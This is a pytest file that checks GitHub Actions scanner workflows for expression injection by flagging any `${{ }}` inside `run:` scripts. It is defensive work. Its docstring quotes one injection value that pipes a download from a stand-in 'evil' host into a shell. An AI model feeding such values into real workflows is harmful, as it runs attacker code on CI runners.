"""Guard against expression injection in the scanner workflows.

GitHub Actions substitutes ``${{ ... }}`` into a ``run:`` script as raw text
*before* the shell parses it. A workflow_dispatch input such as the scan
target, scan ID or client ID is caller-controlled, so a value like
``x"; curl evil | sh; echo "`` becomes shell code on the runner. The same
applies to step/job outputs derived from scan output, and to workflow-level
``env.*`` values that are themselves copied from inputs.

The safe pattern is to map every expression into the step's ``env:`` block
and reference only quoted shell variables in ``run:``. This test enforces
that no ``run:`` script in these workflows contains any ``${{ }}``
expression at all.
"""

import re
from pathlib import Path

import pytest
import yaml

WORKFLOWS_DIR = Path(__file__).resolve().parent.parent / ".github" / "workflows"
SCANNER_WORKFLOWS = ["nuclei.yml", "tls-headers.yml", "metasploit.yml"]

EXPRESSION = re.compile(r"\$\{\{\s*(.*?)\s*\}\}", re.DOTALL)


def find_run_expressions(workflow):
    """Return (job, step, expression) for every ${{ }} inside a run: script."""
    offenders = []
    for job_id, job in (workflow.get("jobs") or {}).items():
        for index, step in enumerate(job.get("steps") or []):
            script = step.get("run")
            if not isinstance(script, str):
                continue
            step_name = step.get("name") or step.get("id") or f"step[{index}]"
            for match in EXPRESSION.finditer(script):
                offenders.append((job_id, step_name, "${{ " + match.group(1) + " }}"))
    return offenders


def load(name):
    return yaml.safe_load((WORKFLOWS_DIR / name).read_text(encoding="utf-8"))


@pytest.mark.parametrize("name", SCANNER_WORKFLOWS)
def test_workflow_parses_and_has_run_steps(name):
    workflow = load(name)
    run_steps = [
        step
        for job in workflow["jobs"].values()
        for step in job.get("steps") or []
        if "run" in step
    ]
    # Guards against the injection check passing vacuously.
    assert run_steps, f"{name}: expected at least one run: step"


@pytest.mark.parametrize("name", SCANNER_WORKFLOWS)
def test_run_scripts_contain_no_expressions(name):
    offenders = find_run_expressions(load(name))
    details = "\n".join(
        f"  {name} :: job '{job}' :: step '{step}' :: {expr}"
        for job, step, expr in offenders
    )
    assert not offenders, (
        f"{len(offenders)} expression(s) interpolated into run: scripts "
        f"(map them through step env: instead):\n{details}"
    )


def test_detector_flags_input_step_and_env_expressions():
    workflow = yaml.safe_load(
        """
jobs:
  scan:
    steps:
      - name: bad
        run: |
          echo "${{ github.event.inputs.target_url }}"
          echo "${{inputs.scan_id}}"
          echo "${{ steps.parse.outputs.high || 0 }}"
          echo "${{ env.TARGET }}"
      - name: good
        env:
          TARGET_URL: ${{ github.event.inputs.target_url }}
        run: echo "$TARGET_URL"
      - name: action
        uses: actions/upload-artifact@v4
        with:
          name: x-${{ github.event.inputs.scan_id }}
"""
    )
    found = find_run_expressions(workflow)
    assert [expr for _, _, expr in found] == [
        "${{ github.event.inputs.target_url }}",
        "${{ inputs.scan_id }}",
        "${{ steps.parse.outputs.high || 0 }}",
        "${{ env.TARGET }}",
    ]
    assert {step for _, step, _ in found} == {"bad"}
